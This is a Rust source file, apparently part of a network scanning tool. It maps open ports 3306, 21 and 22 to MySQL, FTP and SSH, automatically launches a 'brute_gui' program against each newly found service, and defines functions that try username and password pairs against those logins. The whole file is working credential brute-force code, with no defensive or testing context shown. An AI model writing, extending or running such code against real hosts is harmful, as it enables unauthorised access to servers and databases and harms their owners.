use std::collections::HashSet;
use std::net::{IpAddr, SocketAddr, TcpStream};
use std::path::PathBuf;
use std::sync::Mutex;
use std::time::Duration;

use mysql::OptsBuilder;
use ssh2::Session;
use suppaftp::FtpStream;

use crate::i18n::{I18n, Lang};

#[derive(Debug, Clone, Copy, PartialEq, Eq, Hash)]
pub enum Service {
    Mysql,
    Ftp,
    Ssh,
}

impl Service {
    pub fn from_port(port: u16) -> Option<Self> {
        match port {
            3306 => Some(Service::Mysql),
            21 => Some(Service::Ftp),
            22 => Some(Service::Ssh),
            _ => None,
        }
    }

    pub fn from_code(code: &str) -> Option<Self> {
        match code.trim().to_lowercase().as_str() {
            "mysql" => Some(Service::Mysql),
            "ftp" => Some(Service::Ftp),
            "ssh" => Some(Service::Ssh),
            _ => None,
        }
    }

    pub fn as_str(&self) -> &'static str {
        match self {
            Service::Mysql => "mysql",
            Service::Ftp => "ftp",
            Service::Ssh => "ssh",
        }
    }
}

pub struct BruteLauncher {
    lang: Lang,
    launched: Mutex<HashSet<(IpAddr, u16)>>,
}

impl BruteLauncher {
    pub fn new(lang: Lang) -> Self {
        Self {
            lang,
            launched: Mutex::new(HashSet::new()),
        }
    }

    pub fn maybe_launch(&self, ip: IpAddr, port: u16, i18n: &I18n) {
        let service = match Service::from_port(port) {
            Some(service) => service,
            None => return,
        };

        let mut launched = self.launched.lock().unwrap_or_else(|err| err.into_inner());
        if launched.contains(&(ip, port)) {
            return;
        }
        launched.insert((ip, port));
        drop(launched);

        println!("{}", i18n.brute_launch(ip, port));

        if let Err(err) = spawn_brute_gui(ip, port, service, self.lang) {
            eprintln!("Failed to launch brute GUI: {}", err);
        }
    }
}

fn brute_gui_path() -> Option<PathBuf> {
    let exe = std::env::current_exe().ok()?;
    let dir = exe.parent()?;
    let exe_name = if cfg!(windows) {
        "brute_gui.exe"
    } else {
        "brute_gui"
    };
    let candidate = dir.join(exe_name);
    if candidate.exists() {
        Some(candidate)
    } else {
        Some(PathBuf::from(exe_name))
    }
}

fn spawn_brute_gui(ip: IpAddr, port: u16, service: Service, lang: Lang) -> std::io::Result<()> {
    let exe = brute_gui_path().unwrap_or_else(|| PathBuf::from("brute_gui"));
    let mut cmd = std::process::Command::new(exe);
    cmd.arg("--ip")
        .arg(ip.to_string())
        .arg("--port")
        .arg(port.to_string())
        .arg("--service")
        .arg(service.as_str())
        .arg("--lang")
        .arg(lang.as_code());
    cmd.spawn()?;
    Ok(())
}

pub fn brute_attempt(service: Service, ip: &str, port: u16, user: &str, pass: &str) -> bool {
    match service {
        Service::Mysql => brute_mysql(ip, port, user, pass),
        Service::Ftp => brute_ftp(ip, port, user, pass),
        Service::Ssh => brute_ssh(ip, port, user, pass),
    }
}

fn brute_mysql(ip: &str, port: u16, user: &str, pass: &str) -> bool {
    let builder = OptsBuilder::new()
        .ip_or_hostname(Some(ip))
        .tcp_port(port)
        .user(Some(user))
        .pass(Some(pass))
        .tcp_connect_timeout(Some(Duration::from_secs(5)));

    mysql::Conn::new(builder).is_ok()
}

fn brute_ftp(ip: &str, port: u16, user: &str, pass: &str) -> bool {
    let mut ftp = match FtpStream::connect((ip, port)) {
        Ok(ftp) => ftp,
        Err(_) => return false,
    };

    let result = ftp.login(user, pass).is_ok();
    let _ = ftp.quit();
    result
}

fn brute_ssh(ip: &str, port: u16, user: &str, pass: &str) -> bool {
    let timeout = Duration::from_secs(5);
    let socket_addr = match format!("{}:{}", ip, port).parse::<SocketAddr>() {
        Ok(addr) => addr,
        Err(_) => return false,
    };
    let stream = match TcpStream::connect_timeout(&socket_addr, timeout) {
        Ok(stream) => stream,
        Err(_) => return false,
    };
    let _ = stream.set_read_timeout(Some(timeout));
    let _ = stream.set_write_timeout(Some(timeout));

    let mut sess = match Session::new() {
        Ok(sess) => sess,
        Err(_) => return false,
    };
    sess.set_tcp_stream(stream);
    if sess.handshake().is_err() {
        return false;
    }
    if sess.userauth_password(user, pass).is_err() {
        return false;
    }
    sess.authenticated()
}
